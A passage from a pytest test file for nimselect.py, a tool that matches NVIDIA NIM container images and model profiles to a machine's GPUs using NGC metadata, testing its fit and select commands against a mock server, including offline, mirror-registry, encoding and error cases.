    assert facts["environment_summary"]["groups"][0]["pci_device_id"] == H100_PCI
    assert isinstance(facts, dict)
    return facts


def test_fit_with_metadata_file(tmp_path: Path) -> None:
    out = tmp_path / "fit.json"
    env_file = write_env(tmp_path, h100_env())
    with serve(repo_routes()) as server:
        code, payload = run_cli(
            "nimselect.py",
            "fit",
            LLAMA_ID,
            "--env",
            str(env_file),
            "--metadata-file",
            metadata_file(),
            "--top",
            "3",
            "--out",
            str(out),
            env=ngc_env(server),
        )
        requested = list(server.requests)
    assert code == 0, payload
    facts = assert_fits_with_handoff(payload)
    assert facts["metadata"] == "file"
    assert facts["tag"] == "2.1.4"
    assert len(facts["shortlist"]) <= 3
    assert any("--metadata-file" in note and "--tag" in note for note in facts["notes"])
    assert not any(path.startswith(METADATA_PATH) for path in requested)
    assert json.loads(out.read_text(encoding="utf-8")) == facts


def test_fit_via_metadata_api(tmp_path: Path) -> None:
    env_file = write_env(tmp_path, h100_env())
    routes = {
        **repo_routes(),
        METADATA_PATH: (200, fixture_json("ngc", "metadata-llama-3.1-8b-instruct-2.1.4.json")),
    }
    with serve(routes) as server:
        code, payload = run_cli(
            "nimselect.py",
            "fit",
            "nvcr.io/nim/meta/llama-3.1-8b-instruct:2.1.4",
            "--env",
            str(env_file),
            env=ngc_env(server),
        )
        requested = list(server.requests)
    assert code == 0, payload
    facts = assert_fits_with_handoff(payload)
    assert facts["metadata"] == "published"
    assert not any("--metadata-file" in note for note in facts["notes"])
    [query] = [path for path in requested if path.startswith(METADATA_PATH)]
    assert "tag=2.1.4" in query
    assert "llama-3.1-8b-instruct" in query


def test_fit_after_inspect_end_to_end(tmp_path: Path) -> None:
    env_file = tmp_path / "inspected.json"
    code, payload = run_cli(
        "nimselect.py",
        "inspect",
        "--cache-dir",
        str(tmp_path),
        "--out",
        str(env_file),
        env=host_tools(tmp_path),
    )
    assert code == 0, payload
    with serve(repo_routes()) as server:
        code, payload = run_cli(
            "nimselect.py",
            "fit",
            LLAMA_ID,
            "--env",
            str(env_file),
            "--metadata-file",
            metadata_file(),
            env=ngc_env(server),
        )
    assert code == 0, payload
    assert_fits_with_handoff(payload)


def test_fit_offline_with_metadata_file_when_ngc_is_down(tmp_path: Path) -> None:
    env_file = write_env(tmp_path, h100_env())
    with serve({}) as server:
        dead = ngc_env(server)
    code, payload = run_cli(
        "nimselect.py",
        "fit",
        LLAMA_ID,
        "--tag",
        "2.1.4",
        "--env",
        str(env_file),
        "--metadata-file",
        metadata_file(),
        env=dead,
    )
    assert code == 0, payload
    # Offline, NGC cannot say which CPU architectures the image has, and the metadata records
    # none: the profile that would fit stays unconfirmed (arch_not_recorded).
    assert (payload["state"], payload["next"]) == ("unknown", "ask_user")
    facts = payload["facts"]
    best = facts["best_unconfirmed"]
    assert (best["tier"], best["reasons"]) == ("tested", ["arch_not_recorded"])
    assert facts["handoff"]["verdict"] == "unknown"
    assert facts["handoff"]["model_profile"] == best["profile_id"]
    assert any("NGC could not be reached" in note for note in facts["notes"])


def test_offline_a_mirror_tag_named_with_the_tag_flag_is_the_tag_checked() -> None:
    """Offline, fit checks the tag named with --tag: the mirror warning says the same tag."""
    offline = nimselect.resolve_offline(
        "harbor.example.com/nim/meta/llama-3.1-8b-instruct", "2.1.4"
    )
    assert offline is not None
    [mirror] = offline["warnings"]
    assert "the nvcr.io image with the same name and tag" in mirror


def test_fit_without_published_metadata_offers_other_tags(tmp_path: Path) -> None:
    env_file = write_env(tmp_path, h100_env())
    routes = {**repo_routes(), METADATA_PATH: (404, fixture_json("ngc", "metadata-not-found.json"))}
    with serve(routes) as server:
        code, payload = run_cli(
            "nimselect.py",
            "fit",
            LLAMA_ID,
            "--tag",
            "1.15.5",
            "--env",
            str(env_file),
            env=ngc_env(server),
        )
    assert code == 3
    assert (payload["ok"], payload["state"], payload["next"]) == (False, "no_metadata", "ask_user")
    error = payload["errors"][0]
    assert error["code"] == "no_metadata"
    assert "list-model-profiles" in error["fix"]
    assert (
        "offer nim-deploy" in error["fix"] and "nim-select pulls and runs nothing" in error["fix"]
    )
    tags = payload["facts"]["tags_to_try"]
    assert tags[0] == "2.1.4"
    assert "1.15.5" not in tags
    assert len(tags) == 5


def test_fit_metadata_service_error_is_external(tmp_path: Path) -> None:
    env_file = write_env(tmp_path, h100_env())
    failure = {"requestStatus": {"statusCode": "INTERNAL_ERROR", "requestId": "req-500"}}
    with serve({**repo_routes(), METADATA_PATH: (500, failure)}) as server:
        code, payload = run_cli(
            "nimselect.py", "fit", LLAMA_ID, "--env", str(env_file), env=ngc_env(server)
        )
    assert code == 4
    assert payload["next"] == "fix_errors"
    assert payload["errors"][0]["code"] in {"metadata_service_error", "ngc_unreachable"}


def test_fit_rejects_an_invalid_env_file(tmp_path: Path) -> None:
    bad = tmp_path / "env.json"
    bad.write_text("{not json", encoding="utf-8")
    code, payload = run_cli(
        "nimselect.py", "fit", LLAMA_ID, "--env", str(bad), "--metadata-file", metadata_file()
    )
    assert code == 2
    assert payload["errors"][0]["code"] == "env_file_invalid"
    wrong = write_env(tmp_path, {"schema": "something-else"})
    code, payload = run_cli("nimselect.py", "fit", LLAMA_ID, "--env", str(wrong))
    assert code == 2
    assert payload["errors"][0]["code"] == "env_file_invalid"


def test_fit_rejects_an_invalid_metadata_file(tmp_path: Path) -> None:
    env_file = write_env(tmp_path, h100_env())
    meta = tmp_path / "meta.json"
    meta.write_text('{"nothing": 1}', encoding="utf-8")
    code, payload = run_cli(
        "nimselect.py", "fit", LLAMA_ID, "--env", str(env_file), "--metadata-file", str(meta)
    )
    assert code == 2
    assert payload["errors"][0]["code"] == "metadata_file_invalid"


@pytest.mark.parametrize("command", ["fit", "select", "list"])
def test_a_utf16_input_file_is_bad_input_never_a_traceback(tmp_path: Path, command: str) -> None:
    """Windows PowerShell's > writes UTF-16: --env and --metadata-file in UTF-16 are bad input
    (exit 2) that names the file and says how to save it, before any request."""
    good = write_env(tmp_path, h100_env())
    utf16 = tmp_path / "env-utf16.json"
    utf16.write_text(good.read_text(encoding="utf-8"), encoding="utf-16")
    args = {
        "fit": ["fit", LLAMA_ID, "--env", str(utf16), "--metadata-file", metadata_file()],
        "select": ["select", LLAMA_ID, "--env", str(utf16)],
        "list": ["list", "--env", str(utf16), "--source", "ngc"],
    }[command]
    code, payload = run_cli("nimselect.py", *args)
    assert (code, payload["errors"][0]["code"]) == (2, "env_file_invalid")
    assert str(utf16) in payload["errors"][0]["message"]
    assert "not UTF-8" in payload["errors"][0]["message"]
    if command != "fit":
        return
    meta = tmp_path / "meta-utf16.json"
    meta.write_text(Path(metadata_file()).read_text(encoding="utf-8"), encoding="utf-16")
    code, payload = run_cli(
        "nimselect.py", "fit", LLAMA_ID, "--env", str(good), "--metadata-file", str(meta)
    )
    assert (code, payload["errors"][0]["code"]) == (2, "metadata_file_invalid")
    assert "not UTF-8" in payload["errors"][0]["message"]
    assert "PowerShell" in payload["errors"][0]["fix"]


@pytest.mark.parametrize("target", ["host", "k8s"])
@pytest.mark.parametrize("source", ["published", "file"])
def test_fit_with_unknown_gpus_asks_the_user(tmp_path: Path, target: str, source: str) -> None:
    """As select does: an environment where no whole GPU can be counted stops fit before any
    NGC request, with the advice for that target (not ngc_unreachable or no_metadata)."""
    env = h100_env(gpus_known=False, conditions=[{"code": "mig_enabled", "message": "MIG is on"}])
    if target == "k8s":
        env.update(target="k8s", context="ctx", namespace="nim")
    env_file = write_env(tmp_path, env)
    extra = ["--metadata-file", metadata_file()] if source == "file" else []
    with serve(repo_routes()) as server:
        code, payload = run_cli(
            "nimselect.py", "fit", LLAMA_ID, "--env", str(env_file), *extra, env=ngc_env(server)
        )
        requested = list(server.requests)
    assert code == 3
    assert payload["next"] == "ask_user"
    assert payload["errors"][0]["code"] == "gpus_unknown"
    assert requested == []
    fix = payload["errors"][0]["fix"]
    assert ("a context with whole GPUs" in fix) is (target == "k8s")


def test_fit_that_does_not_fit_is_still_ok(tmp_path: Path) -> None:
    tiny = h100_env()
    tiny["groups"][0].update(memory_mib=4096, memory_gb=4.29)
    env_file = write_env(tmp_path, tiny)
    with serve(repo_routes()) as server:
        code, payload = run_cli(
            "nimselect.py",
            "fit",
            LLAMA_ID,
            "--env",
            str(env_file),
            "--metadata-file",
            metadata_file(),
            env=ngc_env(server),
        )
    assert code == 0, payload
    assert payload["ok"] is True
    assert payload["next"] == "ask_user"
    assert payload["facts"]["recommended"] is None
    assert "handoff" not in payload["facts"]
    assert payload["state"] in {"does_not_fit", "unknown"}


def test_fit_rejects_non_positive_limits(tmp_path: Path) -> None:
    env_file = write_env(tmp_path, h100_env())
    for flag in ("--max-gpus", "--top"):
        code, payload = run_cli("nimselect.py", "fit", LLAMA_ID, "--env", str(env_file), flag, "0")
        assert code == 2, flag
        assert payload["errors"][0]["code"] == "bad_input"


def test_scripts_run_under_system_python(tmp_path: Path) -> None:
    """The scripts need Python 3.10 or newer (SKILL.md): --help must work under /usr/bin/python3
    too, when it is that new."""
    python = Path("/usr/bin/python3")
    if not python.exists():
        pytest.skip("no /usr/bin/python3")
    probe = subprocess.run(
        [str(python), "-I", "-c", "import sys; print('%d.%d' % sys.version_info[:2])"],
        capture_output=True,
        text=True,
        stdin=subprocess.DEVNULL,
        timeout=60,
        check=False,
    )
    version = ns.parse_version(probe.stdout)
    if version is None or version < (3, 10):
        found = probe.stdout.strip() or "of an unknown version"
        pytest.skip(f"/usr/bin/python3 is Python {found}; the scripts need 3.10 or newer")
    proc = subprocess.run(
        [str(python), str(SCRIPTS / "nimselect.py"), "fit", "--help"],
        capture_output=True,
        text=True,
        stdin=subprocess.DEVNULL,
        env={**os.environ, "PYTHONDONTWRITEBYTECODE": "1"},
        timeout=60,
        check=False,
    )
    assert proc.returncode == 0, proc.stderr


# --- select ---------------------------------------------------------------------------------

SPARK_ID = f"{LLAMA_ID}-dgx-spark"
OTHER_PCI = "2901:10de"  # B200: a GPU the H100 NVL host does not have


def meta_key(resource_id: str, tag: str) -> str:
    return f"{METADATA_PATH}?resourceId={resource_id}&tag={tag}"


def profile(pid: str, pci: str = H100_PCI, tp: int = 1) -> dict[str, Any]:
    return {
        "profile_id": pid,
        "gpu_device": pci,
        "precision": "fp8",
        "tensor_parallel_size": tp,
        "pipeline_parallel_size": 1,
        "min_vram_per_device_gb": 20.0,
    }


def meta(*profiles: dict[str, Any]) -> tuple[int, dict[str, Any]]:
    return 200, {"profiles": list(profiles)}


FITS = meta(profile("fits-here"))
OTHER_GPU = meta(profile("other-gpu", pci=OTHER_PCI))
TOO_BIG = meta(profile("needs-16", tp=16))


BOTH = ["amd64", "arm64"]


def images_body(archs: dict[str, list[str]]) -> tuple[int, dict[str, Any]]:
    """GET /repos/{id}/images: the CPU architectures of each tag."""
    images = [
        {"tag": tag, "architectureVariants": [{"os": "linux", "architecture": a} for a in arch]}
        for tag, arch in archs.items()
    ]
    return 200, {"images": images}


def search_body(*resource_ids: str) -> dict[str, Any]:
    resources = [{"resourceId": rid, "name": rid.rsplit("/", 1)[-1]} for rid in resource_ids]
    return {"results": [{"groupValue": "CONTAINER", "resources": resources}]}


def select_routes(metadata: dict[str, Any], *hits: str) -> dict[str, Any]:
    """The llama repo (newest 2.1.4; older lines 2.0.13, 1.15.5), a dgx-spark variant, a search
    that finds `hits` (default: the repo, its variant, production branches and the base model)
    and the metadata answers keyed by `resource_id:tag`."""
    found = hits or (
        LLAMA_ID,
        SPARK_ID,
        f"{LLAMA_ID}-pb6",
        f"{LLAMA_ID}-pb25h2",
        "nim/meta/llama-3.1-8b-base",
    )
    spark = {"name": "llama-3.1-8b-instruct-dgx-spark", "tags": ["1.0.0-variant", "latest"]}
    routes: dict[str, Any] = {
        **repo_routes(),
        SEARCH_PATH: (200, search_body(*found)),
        f"/v2/repos/{SPARK_ID}": (200, {**spark, "latestTag": "1.0.0-variant"}),
        f"/v2/repos/{LLAMA_ID}/images": images_body(
            {"2.1.4": BOTH, "2.0.13": BOTH, "1.15.5": BOTH, "1.8.0-RTX": ["amd64"]}
        ),
        f"/v2/repos/{SPARK_ID}/images": images_body({"1.0.0-variant": BOTH}),
    }
    for image, answer in metadata.items():
        resource_id, tag = image.rsplit(":", 1)
        routes[meta_key(resource_id, tag)] = answer
    return routes


def run_select(
    tmp_path: Path, routes: dict[str, Any], *args: str, env: dict[str, Any] | None = None
) -> tuple[int, dict[str, Any], list[str]]:
    env_file = write_env(tmp_path, env or h100_env())
    with serve(routes) as server:
        code, payload = run_cli(
            "nimselect.py",
            "select",
            args[0] if args else LLAMA_ID,
            "--env",
            str(env_file),
            *args[1:],
            env=ngc_env(server),
        )
        requested = list(server.requests)
    return code, payload, requested


def considered(payload: dict[str, Any]) -> list[tuple[str, str, str, str | None]]:
    return [
        (i["tag"], i["kind"], i["metadata"], i["verdict"])
        for i in payload["facts"]["images_considered"]
    ]


def test_select_newest_fits(tmp_path: Path) -> None:
    out = tmp_path / "select.json"
    routes = select_routes(
        {
            f"{LLAMA_ID}:2.1.4": FITS,
            f"{SPARK_ID}:1.0.0-variant": OTHER_GPU,
            f"{LLAMA_ID}:2.0.13": FITS,
        }
    )
    code, payload, requested = run_select(tmp_path, routes, LLAMA_ID, "--out", str(out))
    assert code == 0, payload
    assert (payload["ok"], payload["state"], payload["next"]) == (True, "fits", "confirm_with_user")
    facts = payload["facts"]
    assert facts["image_choice"] == {
        "image": f"nvcr.io/{LLAMA_ID}:2.1.4",
        "kind": "newest",
        "reason": "newest version that fits",
    }
    assert (facts["tag"], facts["metadata"], facts["mapping"]) == ("2.1.4", "published", "exact")
    assert facts["handoff"] == {
        "model": "meta/llama-3.1-8b-instruct",
        "image": f"nvcr.io/{LLAMA_ID}:2.1.4",
        "model_profile": "fits-here",
        "verdict": "fits",
        "backend": None,
        "gpus": "device=0",
        "gpu_ids": [0],
        "gpu_count": 1,
        "gpu_name": "NVIDIA H100 NVL",
        "confirm_with": "list-model-profiles",
    }
    assert considered(payload) == [
        ("2.1.4", "newest", "published", "fits"),
        ("1.0.0-variant", "variant", "published", "does_not_fit"),
        ("2.0.13", "older", "published", "fits"),
        ("1.15.5", "older", "not_published", None),
    ]
    first = facts["images_considered"][0]
    assert (first["profile_id"], first["gpus"], first["resource_id"]) == ("fits-here", 1, LLAMA_ID)
    assert not any(note.startswith("Newer version tags") for note in facts["notes"])
    assert facts["images_considered"][1]["rejected_counts"] == {"gpu_mismatch": 1}
    # production branches and the -base model are never checked, and the notes name the branches
    assert not any("-pb" in path or "8b-base" in path for path in requested)
    [note] = [n for n in facts["notes"] if "Production-branch" in n]
    assert f"{LLAMA_ID}-pb6" in note and f"{LLAMA_ID}-pb25h2" in note
    assert json.loads(out.read_text(encoding="utf-8")) == facts


def test_select_takes_the_hardware_variant_when_the_newest_has_no_profile_here(
    tmp_path: Path,
) -> None:
    routes = select_routes(
        {
            f"{LLAMA_ID}:2.1.4": OTHER_GPU,
            f"{SPARK_ID}:1.0.0-variant": FITS,
            f"{LLAMA_ID}:2.0.13": FITS,
        }
    )
    code, payload, _ = run_select(tmp_path, routes)
    assert code == 0, payload
    facts = payload["facts"]
    assert facts["image_choice"]["kind"] == "variant"
    assert facts["image_choice"]["image"] == f"nvcr.io/{SPARK_ID}:1.0.0-variant"
    assert "no profile that runs here" in facts["image_choice"]["reason"]
    assert (facts["resource_id"], facts["model"]) == (
        SPARK_ID,
        "meta/llama-3.1-8b-instruct-dgx-spark",
    )
    assert facts["handoff"]["image"] == f"nvcr.io/{SPARK_ID}:1.0.0-variant"


def test_select_takes_a_gpu_suffixed_tag_of_the_repo(tmp_path: Path) -> None:
    rtx = h100_env()
    rtx["groups"][0].update(name="NVIDIA RTX 6000 Ada Generation", pci_device_id="26b1:10de")
    rtx["groups"][0]["pci_device_ids"] = ["26b1:10de"]
    routes = select_routes(
        {
            f"{LLAMA_ID}:2.1.4": OTHER_GPU,
            f"{LLAMA_ID}:1.8.0-RTX": meta(profile("rtx", "26b1:10de")),
        },
        LLAMA_ID,
    )
    code, payload, _ = run_select(tmp_path, routes, env=rtx)
    assert code == 0, payload
    assert considered(payload)[:2] == [
        ("2.1.4", "newest", "published", "does_not_fit"),
        ("1.8.0-RTX", "variant", "published", "fits"),
    ]
    assert payload["facts"]["image_choice"]["image"] == f"nvcr.io/{LLAMA_ID}:1.8.0-RTX"
    # taken for the GPU, not because the newer builds are not confirmed to fit: no note names
    # the general builds newer than 1.8.0 that were not checked
    assert not any(n.startswith("Newer version tags") for n in payload["facts"]["notes"])


def test_select_falls_back_to_an_older_version(tmp_path: Path) -> None:
    routes = select_routes(
        {
            f"{LLAMA_ID}:2.1.4": TOO_BIG,
            f"{SPARK_ID}:1.0.0-variant": OTHER_GPU,
            f"{LLAMA_ID}:2.0.13": TOO_BIG,
            f"{LLAMA_ID}:1.15.5": FITS,
        }
    )
    code, payload, _ = run_select(tmp_path, routes)
    assert code == 0, payload
    choice = payload["facts"]["image_choice"]
    assert (choice["kind"], choice["image"]) == ("older", f"nvcr.io/{LLAMA_ID}:1.15.5")
    assert choice["reason"].startswith(
        "older version: the newer images checked are not confirmed to fit (2.1.4: "
    )
    assert "not_enough_gpus" in choice["reason"]
    assert payload["facts"]["tag"] == "1.15.5"
    # the reason names the images checked; a note names the newer builds that were not
    [note] = [n for n in payload["facts"]["notes"] if n.startswith("Newer version tags")]
    assert note == (
        f"Newer version tags of {LLAMA_ID} that were not checked: 2.0.12, 2.0.11, 2.0.10, 2.0.9, "
        "2.0.8, 2.0.7, 2.0.6, 2.0.5, 2.0.4, 2.0.3 and 2 more. Whether they fit is not known; name "
        "one with --tag to check it."
    )


# nim/meta/llama-3.1-8b-instruct on 2026-11-11 (the list fixture's repository record): newest
# 2.1.6, then 2.1.5, 2.1.4, the 2.0 line, the 1.15 line ... and 1.8.0-RTX
LIVE_LLAMA_TAGS: list[str] = fixture_json("list", "repo-meta__llama-3.1-8b-instruct.json")["tags"]


@pytest.mark.parametrize(
    ("gpu", "newer", "expected"),
    [
        ("NVIDIA H100 NVL", [], ["2.1.5", "2.1.4", "2.0.13", "1.15.5"]),
        ("NVIDIA RTX 6000 Ada Generation", [], ["1.8.0-RTX", "2.1.5", "2.0.13", "1.15.5"]),
        ("NVIDIA H100 NVL", ["2.1.8", "2.1.7"], ["2.1.7", "2.1.6", "2.0.13", "1.15.5"]),
    ],
    ids=["h100", "rtx", "two-new-builds"],
)
def test_the_older_lines_keep_their_places(gpu: str, newer: list[str], expected: list[str]) -> None:
    """The earlier builds of the newest's line take only the places --max-images leaves after
    the older lines. Each new build of the line once took one more: on an RTX GPU, where
    1.8.0-RTX takes a place, 1.15.5 was left out, and with 2.1.7 and 2.1.8 published no older line
    would have been checked."""
    tags = [*newer, *LIVE_LLAMA_TAGS]
    repo = {"name": "llama-3.1-8b-instruct", "tags": tags}
    listed = nimselect.ImageList(LLAMA_ID, {})
    newest = choose.Candidate(LLAMA_ID, str(ngc_api.newest_version(tags)), "newest")
    spark = choose.Candidate(f"{LLAMA_ID}-dgx-spark", "1.0.0-variant", "variant")
    env = h100_env()
    env["groups"][0]["name"] = gpu
    limit = choose.DEFAULT_MAX_IMAGES
    later = nimselect.later_candidates(LLAMA_ID, repo, listed, newest.tag, [spark], env, limit)
    kept, dropped = choose.plan([newest, *later], limit)
    assert [c.tag for c in kept] == [newest.tag, spark.tag, *expected]
    assert dropped == []


# Live NGC tags and image digests on 2026-11-11: each `-variant` tag is the same image as the plain
# build with its numbers, with the same metadata.
TWIN_REPOS = {
    "nim/moonshotai/kimi-k2.5": {
        "1.7.0-variant": "sha256:aba5f879b458",
        "latest": "sha256:aba5f879b458",
        "1": "sha256:aba5f879b458",
        "1.7.0": "sha256:aba5f879b458",
        "1.7": "sha256:aba5f879b458",
    },
    "nim/minimax-ai/minimax-m25": {
        "1.7.0": "sha256:c031ab1ebc8c",
        "1.7.0-variant": "sha256:c031ab1ebc8c",
        "1": "sha256:43942fa10760",
        "1.7.1-variant": "sha256:43942fa10760",
        "1.7.1": "sha256:43942fa10760",
        "latest": "sha256:43942fa10760",
    },
}


@pytest.mark.parametrize(
    ("rid", "checked"),
    [
        ("nim/moonshotai/kimi-k2.5", [("1.7.0", "newest")]),
        ("nim/minimax-ai/minimax-m25", [("1.7.1", "newest"), ("1.7.0", "older")]),
    ],
    ids=["kimi-k2.5", "minimax-m25"],
)
def test_select_checks_a_twin_tag_of_one_image_once(
    tmp_path: Path, rid: str, checked: list[tuple[str, str]]
) -> None:
    """A `-variant` tag with the digest of a build checked is that image: select reads its
    metadata once, and it takes no place in --max-images."""
    digests = TWIN_REPOS[rid]
    images = [
        {"tag": tag, "digest": digest, "architectureVariants": [{"os": "linux", "architecture": a}]}
        for tag, digest in digests.items()
        for a in ("amd64",)
    ]
    routes: dict[str, Any] = {
        f"/v2/repos/{rid}": (200, {"name": rid.rsplit("/", 1)[-1], "tags": list(digests)}),
        f"/v2/repos/{rid}/images": (200, {"images": images}),
        SEARCH_PATH: (200, search_body(rid)),
    }
    for tag in digests:
        routes[meta_key(rid, tag)] = OTHER_GPU
    code, payload, requested = run_select(tmp_path, routes, rid)
    assert code == 0, payload
    assert [(i["tag"], i["kind"]) for i in payload["facts"]["images_considered"]] == checked
    assert sum(path.startswith(METADATA_PATH) for path in requested) == len(checked)


def test_select_respects_the_tag_the_user_named(tmp_path: Path) -> None:
    routes = select_routes({f"{LLAMA_ID}:2.1.4": FITS, f"{LLAMA_ID}:2.0.13": OTHER_GPU})
    for args in ([LLAMA_ID, "--tag", "2.0.13"], [f"nvcr.io/{LLAMA_ID}:2.0.13"]):
        code, payload, requested = run_select(tmp_path, routes, *args)
        assert code == 0, payload
        assert (payload["state"], payload["next"]) == ("does_not_fit", "ask_user")
        assert considered(payload) == [("2.0.13", "requested", "published", "does_not_fit")]
        assert payload["facts"]["image_choice"]["kind"] == "requested"
        assert "handoff" not in payload["facts"]
        assert not any(path.startswith(SEARCH_PATH) for path in requested)


def test_select_keeps_going_past_a_404_and_a_metadata_error(tmp_path: Path) -> None:
    failure = (500, {"requestStatus": {"statusCode": "INTERNAL_ERROR", "requestId": "req-500"}})
    routes = select_routes({f"{SPARK_ID}:1.0.0-variant": failure, f"{LLAMA_ID}:2.0.13": FITS})
    code, payload, _ = run_select(tmp_path, routes)
    assert code == 0, payload
    assert considered(payload)[:3] == [
        ("2.1.4", "newest", "not_published", None),
        ("1.0.0-variant", "variant", "error", None),
        ("2.0.13", "older", "published", "fits"),
    ]
    assert "req-500" in payload["facts"]["images_considered"][1]["error"]
    reason = payload["facts"]["image_choice"]["reason"]
    assert "2.1.4: no published profiles" in reason
    assert "metadata could not be read" in reason


def test_select_mirror_ref_maps_by_name_with_a_warning(tmp_path: Path) -> None:
    routes = select_routes({f"{LLAMA_ID}:2.1.4": OTHER_GPU, f"{LLAMA_ID}:2.0.13": FITS})
    ref = "registry.example.com/nim/meta/llama-3.1-8b-instruct"
    code, payload, _ = run_select(tmp_path, routes, ref)
    assert code == 0, payload
    facts = payload["facts"]
    assert (facts["mapping"], facts["resource_id"], facts["tag"]) == ("by_name", LLAMA_ID, "2.0.13")
    assert any("handed off, as the nvcr.io image" in w for w in facts["warnings"])
    # select chose another image than the newest: the user checks that the mirror carries it
    [carries] = [w for w in facts["warnings"] if "registry.example.com carries" in w]
    assert "is not the one named" in carries and f"{LLAMA_ID}:2.0.13" in carries
    assert facts["handoff"]["image"] == f"nvcr.io/{LLAMA_ID}:2.0.13"


@pytest.mark.parametrize("suffix", ["", ":latest"])
def test_a_mirror_ref_without_a_version_warns_that_the_tag_was_chosen_on_ngc(
    tmp_path: Path, suffix: str
) -> None:
    """No tag (or `latest`) on a mirror: the tag comes from NGC, so the user checks the mirror
    carries it, even when select takes the newest image."""
    ref = f"registry.example.com/nim/meta/llama-3.1-8b-instruct{suffix}"
    code, payload, _ = run_select(tmp_path, select_routes({f"{LLAMA_ID}:2.1.4": FITS}), ref)
    assert code == 0, payload
    facts = payload["facts"]
    assert facts["image_choice"]["kind"] == "newest"
    [carries] = [w for w in facts["warnings"] if "registry.example.com carries" in w]
    assert "The tag 2.1.4 was chosen on NGC" in carries and f"{LLAMA_ID}:2.1.4" in carries
    assert facts["handoff"]["image"] == f"nvcr.io/{LLAMA_ID}:2.1.4"
    meta_file = tmp_path / "metadata.json"
    meta_file.write_text(json.dumps({"profiles": [profile("fits-here")]}), encoding="utf-8")
    with serve(select_routes({})) as server:
        code, payload = run_cli(
            "nimselect.py", "fit", ref, "--env", str(write_env(tmp_path, h100_env())),
            "--metadata-file", str(meta_file), env=ngc_env(server),
        )  # fmt: skip
    assert code == 0, payload
    assert any("chosen on NGC" in w and "carries" in w for w in payload["facts"]["warnings"])
    # a tag the user named, in the reference or with --tag, is checked as it is: no extra warning
    bare = ref.split(":")[0]
    for named in ([f"{bare}:2.1.4"], [bare, "--tag", "2.1.4"]):
        code, payload, _ = run_select(tmp_path, select_routes({f"{LLAMA_ID}:2.1.4": FITS}), *named)
        assert code == 0, payload
        warnings = payload["facts"]["warnings"]
        assert any("with the same name and tag" in w for w in warnings), warnings
        assert not any("carries" in w or "chosen on NGC" in w for w in warnings), warnings


def test_a_mirror_alias_is_checked_as_the_build_it_stands_for(tmp_path: Path) -> None:
    """harbor.example.com/...:1.7 is checked as 1.7.0-variant: the warnings say the tag was chosen
    on NGC, never that it is the same tag."""
    routes = {
        f"/v2/repos/{QWEN35_ID}": (200, {"name": "qwen3.5-35b-a3b", "tags": QWEN35_TAGS}),
        f"/v2/repos/{QWEN35_ID}/images": same_image(QWEN35_TAGS),
        meta_key(QWEN35_ID, "1.7.0-variant"): FITS,
    }
    code, payload, _ = run_select(tmp_path, routes, f"harbor.example.com/{QWEN35_ID}:1.7")
    assert code == 0, payload
    warnings = payload["facts"]["warnings"]
    assert not any("same name and tag" in w for w in warnings), warnings
    assert any("same name (the tag is chosen on NGC)" in w for w in warnings), warnings
    [carries] = [w for w in warnings if "harbor.example.com carries" in w]
    assert "The tag 1.7.0-variant was chosen on NGC" in carries
    assert payload["facts"]["image_choice"]["reason"] == "the build `1.7` stands for; it fits"


def test_a_mirror_path_with_another_team_is_searched_by_name() -> None:
    """registry.example.com/ai-models/REPO: `ai-models` is no NGC team, so NGC is searched."""
    routes = {SEARCH_PATH: (200, fixture_json("ngc", "search-llama.json")), **repo_routes()}
    with serve(routes) as server:
        code, payload = run_cli(
            "nimselect.py",
            "resolve",
            "registry.example.com/ai-models/llama-3.1-8b-instruct:2.1.4",
            env=ngc_env(server),
        )
        requested = list(server.requests)
    assert code == 0, payload
    facts = payload["facts"]
    assert (facts["resource_id"], facts["tag"], facts["mapping"]) == (LLAMA_ID, "2.1.4", "search")
    assert "/v2/repos/nim/ai-models/llama-3.1-8b-instruct" in requested
    assert any("nim/ai-models/llama-3.1-8b-instruct" in n and LLAMA_ID in n for n in facts["notes"])
    # the warnings name the NGC repository the search found, not "the same name"
    [mirror] = [w for w in facts["warnings"] if "handed off, as" in w]
    assert f"as nvcr.io/{LLAMA_ID} (found by a search for its name), with the same tag" in mirror
    [carries] = [w for w in facts["warnings"] if "registry.example.com carries" in w]
    assert "found by a search for the name" in carries and f"{LLAMA_ID}:2.1.4" in carries


def test_select_without_any_metadata_asks_the_user(tmp_path: Path) -> None:
    code, payload, _ = run_select(tmp_path, select_routes({}))
    assert code == 3
    assert (payload["ok"], payload["state"], payload["next"]) == (False, "no_metadata", "ask_user")
    assert payload["errors"][0]["code"] == "no_metadata"
    assert {m for _, _, m, _ in considered(payload)} == {"not_published"}
    tags = payload["facts"]["tags_to_try"]
    assert tags and not {"2.1.4", "2.0.13", "1.15.5"} & set(tags)


def test_select_with_only_metadata_errors_is_external(tmp_path: Path) -> None:
    failure = (500, {"requestStatus": {"statusCode": "INTERNAL_ERROR", "requestId": "req-500"}})
    routes = select_routes({}, LLAMA_ID)
    routes[METADATA_PATH] = failure
    code, payload, _ = run_select(tmp_path, routes)
    assert code == 4
    assert payload["errors"][0]["code"] == "metadata_service_error"
    assert payload["facts"]["images_considered"]


def test_select_reports_the_real_code_of_other_ngc_errors(tmp_path: Path) -> None:
    forbidden = (403, {"requestStatus": {"statusCode": "FORBIDDEN", "requestId": "req-403"}})
    routes = select_routes({}, LLAMA_ID)
    routes[METADATA_PATH] = forbidden
    code, payload, _ = run_select(tmp_path, routes)
    assert code == 4
    assert payload["errors"][0]["code"] == "ngc_http_error"
    assert {i["error_code"] for i in payload["facts"]["images_considered"]} == {"ngc_http_error"}


def test_select_stops_when_ngc_asks_for_fewer_requests(tmp_path: Path) -> None:
    """A 429 that stays after the retries stops select (exit 4, ngc_rate_limited): it checks no
    further image, as more requests would only be refused."""
    too_many = (429, {"requestStatus": {"statusCode": "TOO_MANY_REQUESTS", "requestId": "r-429"}})
    routes = select_routes({}, LLAMA_ID)
    routes[METADATA_PATH] = too_many
    code, payload, requested = run_select(tmp_path, routes)
    assert (code, payload["errors"][0]["code"]) == (4, "ngc_rate_limited")
    assert "HTTP 429" in payload["errors"][0]["message"]
    assert len([path for path in requested if path.startswith(METADATA_PATH)]) == 3


def test_select_with_404s_and_an_error_is_no_metadata(tmp_path: Path) -> None:
    failure = (500, {"requestStatus": {"statusCode": "INTERNAL_ERROR", "requestId": "req-500"}})
    code, payload, _ = run_select(
        tmp_path, select_routes({f"{LLAMA_ID}:2.0.13": failure}, LLAMA_ID)
    )
    assert code == 3
    assert (payload["state"], payload["errors"][0]["code"]) == ("no_metadata", "no_metadata")
    assert f"{LLAMA_ID}:2.0.13" in payload["errors"][0]["message"]
    [failed] = [i for i in payload["facts"]["images_considered"] if i["metadata"] == "error"]
    assert (failed["error_code"], "req-500" in failed["error"]) == ("metadata_service_error", True)


